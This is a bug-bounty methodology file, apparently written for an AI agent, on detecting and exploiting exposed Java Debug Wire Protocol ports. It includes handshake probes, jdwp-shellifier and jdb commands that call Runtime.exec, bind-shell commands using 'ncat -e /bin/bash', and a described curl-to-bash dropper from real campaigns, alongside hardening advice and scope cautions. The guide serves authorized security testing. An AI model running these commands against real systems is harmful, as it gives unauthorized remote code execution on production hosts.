---
technology: "Java Debug Wire Protocol (JDWP)"
kind: bug-bounty-methodology
audience: ai-agent
family: java
version: 1.1 (upstream-only new unit, enriched)
source: "rewritten from HackTricks (src/network-services-pentesting/pentesting-jdwp-java-debug-wire-protocol.md), CC BY-NC 4.0, accessed 2026-11-13; enriched 2026-12-02 against Wiz Research (in-the-wild 2025 campaign) and Oracle JPDA/JDWP primary specs"
status: upstream-only
last-refresh: 2026-12-02
provenance: "upstream-only: zero corpus evidence by design — methodology built from the upstream reference and primary sources. Verified 2026-11-13: IOActive research post (five-step chain, protocol properties, tested JDK set, IBM JDK banner-first, nmap jdwp-exec IDSizes caveat); hugsy/jdwp-shellifier README — current fork usage verified as jdwp-shellifier.py [-t IP] [-p PORT] [--break-on JAVA_METHOD] [-c COMMAND] (the original IOActive script spelled the command option --cmd); nmap nsedoc jdwp-exec (argument jdwp-exec.cmd, injects the JDWPSystemInfo class from nselib/jdwp-class/). Enrichment 2026-12-02 (Claude Opus 4.8 + web research): Wiz Research 'Exposed JDWP Exploited in the Wild' (Shriki & Tikochinski, 2025-07-02) — honeypot on port 5005, JDWP-Handshake probe, loaded-class enumeration, CreateString/INVOKESTATICMETHOD_SIG/INVOKEMETHOD_SIG invocation chain, 'variant of jdwp-shellifier with additional features', curl|bash dropper → modified XMRig renamed `logrotate`, systemd/rc.local/shell-rc/cron persistence with `chattr +i`, GreyNoise-sourced 6,000+ unique scanning IPs/90 days, framework debug-mode auto-start list (TeamCity, Jenkins, Selenium Grid, Elasticsearch, Quarkus, Spring Boot, Apache Tomcat); Oracle JPDA 'Connection and Invocation Details' + JDK 9 release notes — bare `address=PORT` binds loopback only since JDK 9, external exposure requires explicit host/`*`/`0.0.0.0`; Oracle JDWP spec — 14-byte handshake both directions, big-endian packet format, VirtualMachine command set (Version cmd 1, IDSizes cmd 7, Capabilities cmd 12). Companion overview: [[jdwp|JDWP]]."
---

# JDWP bug bounty methodology

**In scope:** any JVM reachable with a `dt_socket` JDWP transport — HotSpot/OpenJDK, Oracle JDK, IBM JDK, and the application servers and CI/dev tooling that launch one (Tomcat JPDA, Jenkins, TeamCity, Spring Boot, Quarkus, Elasticsearch, Selenium Grid, and anything started with a debug agent). The protocol is vendor- and version-invariant, so the method does not change with the JVM.

**Out of scope:** JMX/RMI management ports (that is [[java-rmi]]), application-layer deserialization ([[java-deserialization]]), and agent transports other than `dt_socket` (shared-memory `dt_shmem` is local-only and off the wire). Nothing here needs a bug in the target's code.

**Audience:** bug bounty hunters and red teamers under written authorization. Every action below runs **as the JVM's OS user** and every breakpoint you arm **pauses application threads** — so treat this exactly like RCE on a production process. Prefer the non-intrusive info-only proof first; gate command execution, payload drops, and anything state-changing on explicit scope. Single-request, low-volume, evidence-first throughout.

Target model: a JVM listening with a `dt_socket` debug transport. There is no credential stage — reachability is the whole gate. Everything you execute runs as the JVM's OS user, and every breakpoint you arm pauses application threads; scope authorization accordingly, and prefer the non-intrusive info-only mode for the first proof.

## The JDWP security model in one line

**A completed 14-byte handshake *is* the authentication.** JDWP has no credentials, no encryption, and no per-command authorization; a debugger can enumerate every loaded class, read and write heap and stack values, set breakpoints, and — the money primitive — *invoke arbitrary methods* (`ClassType/InvokeMethod` statically, `ObjectReference/InvokeMethod` on live objects). Nothing is memory-corrupted: the protocol simply grants a connecting peer the powers a debugger legitimately holds. So the entire engagement reduces to one question — *can you reach the port* — and the entire finding is *reachability plus a one-command proof*. This is why nobody files "debug port open" until you show the shell; your job is to supply the shell cheaply and safely.

One modern wrinkle sharpens the exposure into a *deliberate misconfiguration* worth reporting as such: **since JDK 9 a bare `address=PORT` binds loopback only** (see Phase 1.4). An externally reachable JDWP on any current JVM therefore means someone wrote `address=*:PORT` or `address=0.0.0.0:PORT` — an explicit choice to publish a debugger to the network, not an accident of a default. Name that in the report.

## Triage table — where the money is

Work top to bottom. Row 1 is report-worthy on its own; rows 2–3 are the escalation to Critical.

| Priority | Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | Handshake echo on any port | `JDWP-Handshake` probe answered | yes | Confirmed JDWP + version via `VirtualMachine/Version` — Info/Low on its own (unauthenticated debugger exposure), and the precursor to RCE |
| 2 | Reachable debug transport | tooling that negotiates IDSizes | yes | Method invocation → command execution as the JVM user — **Critical** |
| 3 | nmap `jdwp-exec` NSE | script works on the target's structure sizes | yes | Command output via injected class — often fails (hardcoded sizes); use as secondary |

**Noise/scope discipline (read before touching row 2):** command execution and every breakpoint you arm *pause live application threads* and *run as the JVM user* — this is production RCE, not a scanner check. Do not drop binaries, add persistence, or run anything destructive. The in-the-wild 2025 campaigns (Phase 7) did exactly that — miner drop, `chattr +i` persistence, process-killing — which is precisely what you are *not* authorized to imitate. Your deliverable is the info-only read (row 1→2 boundary) plus, where scope allows, a single benign `id`/`hostname`.

## Phase 1 — detect and fingerprint

Goal: confirm JDWP, capture the version fingerprint, and establish *intent* (a deliberately published debugger) for the report. Precondition: a TCP-reachable candidate port.

```bash
# One-probe confirmation: the peer must echo the exact 14-byte string
printf 'JDWP-Handshake' | nc -w 3 TARGET_IP 8000
```

Expected output on a positive: the service echoes `JDWP-Handshake` back verbatim (14 ASCII bytes, no framing). Anything else — a reset, a timeout, an HTTP/other banner — is not JDWP. The handshake is bidirectional and identical in both directions, which is why a single probe both finds and confirms the service.

- `nmap -sV` identifies the service on scans; internet-wide, Shodan-style banner queries (`JDWP-Handshake`) catch even IBM JDK builds observed announcing the banner *without* a probe. Passive scanner-reputation feeds (GreyNoise tags JDWP scanning as its own activity class) corroborate that these ports draw constant opportunistic traffic — Wiz counted 6,000+ unique source IPs sweeping for JDWP over a 90-day window in 2025, so a public port is likely already being probed by others; move deliberately and own your traffic.
- After the handshake, the `VirtualMachine/Version` reply (VirtualMachine command set, command 1) gives `vmVersion`/`vmName` (e.g. `OpenJDK 64-Bit Server VM, 11.0.16`, jdwp protocol `11.0`) — record it; it decides nothing about exploitability (the primitive is version-independent) but anchors the report. The companion `VirtualMachine/IDSizes` (command 7) returns the target's variable-width structure sizes — the values every correct client must negotiate before it can parse object/field/method IDs (see Phase 4 for why the NSE script's hardcoding of these matters).

### 1.1 Confirm intent on a host you can inspect

```bash
# On a host you can read: find the debug agent in the launch flags
ps aux | grep -iE 'agentlib:jdwp|Xrunjdwp|jdwp' | grep -v grep
```

Look for `-agentlib:jdwp`, legacy `-Xrunjdwp` (paired with `-Xdebug` on pre-9 JVMs), or `jdwp` inside `JAVA_OPTS`/`JAVA_TOOL_OPTIONS`/container env (watch for the `jdwk` typo when grepping). The suboptions tell you the posture: `server=y` means the JVM is listening (vs. attaching out); `suspend=n` means it ran straight to `main` without waiting for a debugger (the production/CI default — the app is live, threads are running, breakpoints will fire on real traffic); `suspend=y` means it blocked at startup waiting for an attach.

### 1.2 Ports and where they come from

Conventional ports to sweep: 8000 (Tomcat JPDA), 5005 (IDE / Spring Boot / the port in most `-agentlib` copy-paste), 8787, 8080, plus whatever the launch flags say. The protocol has **no affinity for any port** — 8000 is only Tomcat's convention — so enumerate the launch flags over assuming a number.

### 1.3 Frameworks that start a JDWP server in "debug mode"

A whole class of exposures is a framework's debug switch left on in a promoted image. Named builds observed auto-starting a JDWP server when run in debug mode (Wiz, 2025): **TeamCity, Jenkins, Selenium Grid, Elasticsearch, Quarkus, Spring Boot, Apache Tomcat.** When you fingerprint one of these on an unusual port, check the debug port *first* — it is the shortest path to RCE and the least likely to be firewalled, because "it's just for troubleshooting."

### 1.4 The bind-default tell (JDK 9+) — turn exposure into a deliberate-misconfig finding

Since JDK 9, a bare numeric `address=5005` binds the debug socket to **loopback only** (equivalent to `localhost:5005`); reaching it from another host requires an explicit `address=*:5005`, `address=0.0.0.0:5005`, or a routable host/IP. The `*` ("all interfaces") form is called out in the JDK 9 release notes as *not secure and not recommended*. Consequence for your report: on any JVM ≥ 9, an externally reachable JDWP is **not** a default gone wrong — someone deliberately published it. (OpenJDK tracked adding a startup security warning for external binds under JDK-8329414, 2025 — still a proposal; absence of a warning in logs does not make the exposure safe.) Pre-9 JVMs additionally require `-Xdebug` before any transport works, and historically bound `0.0.0.0` with a bare address — so "legacy JVM" and "modern JVM deliberately opened" are different stories in the writeup.

**Evidence to capture (Phase 1):** the raw handshake echo (hex or text), the full `VirtualMachine/Version` string, the port, and — where you can see it — the exact `-agentlib`/`JAVA_OPTS` string showing `*:`/`0.0.0.0:`. That quartet proves "unauthenticated remote debugger, deliberately bound to the network" before you invoke a single method.

## Phase 2 — exploit with jdwp-shellifier

Goal: escalate confirmed JDWP to a demonstrated primitive, starting with the non-intrusive info-only read. Precondition: a port that answered the Phase 1 handshake.

The maintained Hugsy fork of IOActive's script (Python 3; the original IOActive script used the long option `--cmd`, the fork documents `-c`):

```bash
# Info-only mode (default): reads OS/Java version through Java — the non-intrusive PoC
python3 jdwp-shellifier.py -t TARGET_IP -p 8000
# Command execution (runs as the JVM's OS user)
python3 jdwp-shellifier.py -t TARGET_IP -p 8000 -c 'ncat -l -p 1337 -e /bin/bash'
# More stable breakpoint: fires on near-any activity, no service interaction needed
python3 jdwp-shellifier.py -t TARGET_IP -p 8000 --break-on 'java.lang.String.indexOf' -c 'ncat -l -p 1337 -e /bin/bash'
```

Expected output of **info-only** mode: the script negotiates IDSizes, enumerates classes, and prints the target's OS name, architecture, and Java version — read *through Java*, by invoking `System.getProperty(...)` on the live VM. Because it executes no external code and drops nothing, it is the safe proof-of-concept: it demonstrates the method-invocation primitive (the whole finding) without running a command. **Stop here for row-1/row-2 evidence** unless scope explicitly authorizes command execution.

- Default breakpoint `java.net.ServerSocket.accept` needs one incoming connection to the target service to fire — poke the app if nothing happens.
- Stability ladder (verified operator lore from the original research): `String.indexOf` breakpoint > `ServerSocket.accept`; and executing an uploaded backdoor binary once beats driving repeated debugger invocations.
- The script implements the full chain for you: class/method discovery for `java.lang.Runtime`, event arming, payload string allocation, `getRuntime()` and `exec()` invocation, with suspend/resume to limit disruption.

### 2.1 The chain as protocol commands (what the script — and real attackers — actually send)

Knowing the command sequence lets you recognize it in a capture, hand-drive it with `jdb` (Phase 3), and describe it precisely in a report. The invocation chain is:

1. `VirtualMachine/AllClasses` (enumerate loaded classes) → find `java.lang.Runtime`.
2. `ReferenceType/Methods` on `Runtime` → resolve `getRuntime()` and `exec(String)`.
3. Arm an `EventRequest/Set` breakpoint on a frequently-called method to obtain a **live thread context** (the invocation primitive requires a suspended thread frame).
4. Trigger it; the `Event/Composite` notification hands you a thread reference.
5. `VirtualMachine/CreateString` — allocate your command string on the target heap.
6. `ClassType/InvokeMethod` on `Runtime.getRuntime()` (static) → `ObjectReference/InvokeMethod` on the returned object's `exec(...)`.

This is exactly the sequence Wiz observed in the wild in 2025 (`CreateString`, then static invoke of `getRuntime()` via the `INVOKESTATICMETHOD` path, then `exec()` via the instance-invoke path), driven by "a variant of jdwp-shellifier with additional features." The attacker's command string was a two-stage `curl -o /tmp/<file> -s <url>` then `bash /tmp/<file>` dropper — the generic shape of post-exploitation you will *describe* but not reproduce.

**Evidence to capture (Phase 2):** the info-only output (OS/arch/Java version read through the VM) is the clean PoC. If scope authorizes execution, run **one** benign command (`id`, `hostname`, `uname -a`), capture its output, and stop — do not stage a payload, open a listener you leave running, or iterate. Note the breakpoint method you used and whether you had to generate traffic to fire it.

## Phase 3 — stock-JDK path with jdb (attacker-side only)

When policy bars third-party scripts, the JDK's own `jdb` client performs the same chain interactively — nothing is installed on the target; `jdb` runs on your machine and speaks JDWP over the wire. Precondition: a JDK on the operator host and a port that answered the handshake.

```text
jdb -attach TARGET_IP:8000
> stop in java.lang.String.indexOf        # arm the context-supplying breakpoint
> cont                                     # resume; use the app until it fires
                                           # breakpoint hit → you hold a live thread frame
> print java.lang.Runtime.getRuntime().exec("id")
```

Expected flow: `-attach` performs the handshake and prints the VM it connected to; `stop in` confirms the breakpoint is set; after `cont`, the prompt returns only when the breakpoint fires (generate traffic against the app if it does not). Once stopped, you hold a live frame and expression evaluation runs *in the debuggee*.

Expression evaluation at a breakpoint frame compiles and runs Java *in the debuggee* — the same `ClassType/InvokeMethod`/`ObjectReference/InvokeMethod` primitives under a REPL. Wrap output capture yourself (`Scanner` over `getInputStream()`) since `print` shows the returned object, not command output. Subcommands you will use: `stop in`, `cont`, `threads`, `where`, `print`.

```text
# Capture command output instead of a Process handle (one-liner at the frame)
> print new java.util.Scanner(java.lang.Runtime.getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next()
```

**Evidence to capture (Phase 3):** the `jdb` session transcript showing the attach banner, the breakpoint hit, and one benign command's captured stdout. The transcript doubles as proof that no target-side tooling was needed.

## Phase 4 — nmap NSE (secondary)

```bash
nmap -p 8000 --script jdwp-exec --script-args jdwp-exec.cmd='id' TARGET_IP
```

Injects the `JDWPSystemInfo` class (from `nselib/jdwp-class/`) and runs its method with your command. Known caveat from the primary research: the script historically hardcodes `IDSizes` values, so it fails against JVMs whose structure sizes differ — treat a clean shellifier result as authoritative over an NSE failure. Expected on success: the command's stdout in the script output; on the common failure, a negotiation/parse error rather than a shell. Because it fires without a breakpoint, it is a fast first touch — but a failure here falsifies nothing; fall back to Phase 2.

## Configuration pairs — exposed vs. hardened launch

JDWP has no vulnerable *code*; the failure mode is a launch/config decision. These are the pairs to recognize in an accessible unit file, Dockerfile, or `ps` output, and to cite in remediation.

```bash
# VULNERABLE — debug agent published to every interface, baked into a promoted image
java -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=*:5005 -jar app.jar
# VULNERABLE (legacy spelling, pre-JDK-9, historically bound 0.0.0.0)
java -Xdebug -Xrunjdwp:transport=dt_socket,server=y,suspend=n,address=5005 -jar app.jar
```

```bash
# SECURE — bound to loopback (the JDK 9+ default for a bare port); reached only over an
# authenticated tunnel, and absent from production images entirely
java -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=127.0.0.1:5005 -jar app.jar
#   operator attaches through SSH, which supplies the authentication JDWP lacks:
#   ssh -L 5005:127.0.0.1:5005 operator@app.example.com
```

The security-relevant deltas: `address=*:`/`0.0.0.0:` (all interfaces) vs `127.0.0.1:`/bare-port (loopback); the debug agent present at all vs. stripped from the production profile; and whether a network ACL or SSH tunnel sits in front. A tunnel or loopback bind reduces exposure but adds **no protocol authentication** — the gate is still pure reachability, so "we tunnel it" is mitigation, not a fix, and the only real fix is "not listening where an attacker can reach it."

## Decision points

- Handshake answered → report-worthy on its own (unauthenticated debugger exposure); proceed to info-only mode for evidence, then command execution per scope.
- JVM is ≥ 9 and the port is externally reachable → the operator explicitly wrote `*:`/`0.0.0.0:`; frame it as a deliberate misconfiguration, not a stray default (Phase 1.4).
- Shellifier hangs at "waiting for event" → wrong breakpoint frequency: switch to `String.indexOf` or generate traffic against the app.
- NSE `jdwp-exec` errors but the handshake succeeded → IDSizes mismatch, not a secure target; fall back to shellifier/`jdb` before concluding anything.
- Windows targets → the same invocation chain works (`Runtime.exec` with `cmd /c`); only your payload syntax changes.
- Info-only read succeeds but scope bars command execution → stop; the demonstrated method-invocation primitive is already the finding. Do not drop a payload to "prove impact."
- Hardening notes for the report: bind the transport to loopback or drop the flag in production; a tunnel reduces exposure but adds no protocol authentication; firewall the debug port; strip the debug agent from the production launch profile.

## Current-year advisory & campaign table (verified)

JDWP has **no product CVE** — unauthenticated debugger access is the protocol's documented design (think CWE-489, active-debug-code / exposure), so the "advisory" that matters is live exploitation and the framework defaults that produce exposure. Weighted to current-year, technique-defining items:

| When | Source | What it establishes (live technique) |
|---|---|---|
| 2025-07 | Wiz Research, "Exposed JDWP Exploited in the Wild" | Full in-the-wild chain: `JDWP-Handshake` scan → class/method enumeration → `CreateString` + static/instance `InvokeMethod` of `Runtime.exec` → `curl|bash` dropper → modified XMRig (renamed to a benign-looking `logrotate`) with systemd/rc.local/shell-rc/cron persistence and `chattr +i`; "variant of jdwp-shellifier with additional features"; exploitation **within hours** of exposure; honeypot on port **5005** |
| 2025 (H1) | GreyNoise (via Wiz) | **6,000+ unique IPs** sweeping for JDWP over 90 days — public debug ports are under continuous opportunistic scan |
| 2025 | hpingbot botnet reporting | Same exposed-JDWP vector repurposed for a DDoS botnet (hping3-based) rather than mining — demonstrates the exposure is a generic initial-access primitive, not a single actor's trick |
| 2025 | OpenJDK JDK-8329414 (proposal) | Movement toward a startup **security warning when JDWP binds to an external address** — confirms upstream treats external binds as the dangerous case; not yet a guaranteed log line |
| 2014 | IOActive, "Hacking the Java Debug Wire Protocol" (one line of context) | Original five-step chain and the `IDSizes`-hardcoding caveat for nmap `jdwp-exec`; still how every client works |

The point of the table: you are not matching a version to a CVE — you are confirming a reachable, unauthenticated debugger and citing that this exact exposure is actively weaponized this year, which is what moves a triager from "info" to "critical."

## Coverage closeout — falsifiable claims

Frame your coverage as claims you tried to *disprove*. For each, record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A JDWP service is reachable and unauthenticated | the candidate port does not echo `JDWP-Handshake`, or is reachable only from loopback/an authenticated tunnel you were given (Phase 1) |
| The exposure is a deliberate external bind, not a stray default | the JVM is ≥ 9 and the port is loopback-bound (`address=PORT`/`127.0.0.1:`) — not externally reachable (Phase 1.4) |
| The method-invocation primitive works against this VM | info-only mode fails to read properties through the VM *and* `jdb` cannot evaluate an expression at a frame (Phases 2–3) |
| Command execution is achievable as the JVM user | with authorization, no breakpoint fires and no invocation path yields command output across shellifier, `jdb`, and NSE (Phases 2–4) |
| The finding needs more than reachability to matter | you cannot articulate RCE-as-the-JVM-user from the demonstrated primitive — i.e. the info-only read genuinely bounds the impact |

The claim you can rarely close from outside without crossing a line: *full command execution* on a production host, because proving it means running a command as the service account. Where scope stops you at info-only, say so — the demonstrated invocation primitive already establishes RCE; a single `id` would only confirm what the method proves. Name the residual as "execution not exercised under scope," not as uncertainty about whether it would work.

## Tool mapping (named in prose)

jdwp-shellifier (Hugsy fork; original by IOActive) as the primary client; `jdb`, bundled with the stock JDK, as the no-extra-tooling alternative; nmap with the jdwp-exec NSE script as scan-time execution; nc/ncat for the handshake probe and catch shells; masscan or fleet scans over the conventional ports for discovery; Shodan/GreyNoise banner and scanner-tag queries for passive discovery and exposure corroboration.

## References

- Oracle, JDWP specification (handshake, packet format, VirtualMachine command set incl. Version/IDSizes/Capabilities) — https://docs.oracle.com/en/java/javase/21/docs/specs/jdwp/jdwp-spec.html
- Oracle, JDWP protocol / VirtualMachine Command Set — https://docs.oracle.com/en/java/javase/21/docs/specs/jdwp/jdwp-protocol.html
- Oracle, JPDA "Connection and Invocation Details" (`-agentlib:jdwp` suboptions: transport/server/suspend/address/onthrow/onuncaught/launch; loopback-when-host-empty) — https://docs.oracle.com/en/java/javase/21/docs/specs/jpda/conninv.html
- OpenJDK JDK-8329414, proposal to warn when remote debugging binds to an external address (2025) — https://bugs.openjdk.org/browse/JDK-8329414
- Wiz Research, "Exposed JDWP Exploited in the Wild: What Happens When Debug Ports Are Left Open" (Shriki & Tikochinski, 2025-07-02) — https://www.wiz.io/blog/exposed-jdwp-exploited-in-the-wild
- The Hacker News, "Alert: Exposed JDWP Interfaces Lead to… Cryptomining" (2025-07) — https://thehackernews.com/2025/07/alert-exposed-jdwp-interfaces-lead-to.html
- SC Media, exposed-JDWP activity and the hpingbot botnet (2025) — https://www.scworld.com/brief/attacks-involving-open-jdwp-interfaces-new-hpingbot-botnet-uncovered
- IOActive, Christophe Alladoum, "Hacking the Java Debug Wire Protocol — or How I Met Your Java Debugger" (2014; original five-step chain, IDSizes caveat) — https://www.ioactive.com/hacking-java-debug-wire-protocol-or-how/
- hugsy/jdwp-shellifier (maintained fork; `-t/-p/--break-on/-c`, info-only default) — https://github.com/hugsy/jdwp-shellifier
- nmap NSE, jdwp-exec (`jdwp-exec.cmd` arg; injects `JDWPSystemInfo` from `nselib/jdwp-class/`) — https://nmap.org/nsedoc/scripts/jdwp-exec.html
- Oracle, `jdb` reference (attach/stop/cont/print subcommands) — https://docs.oracle.com/en/java/javase/21/docs/specs/man/jdb.html
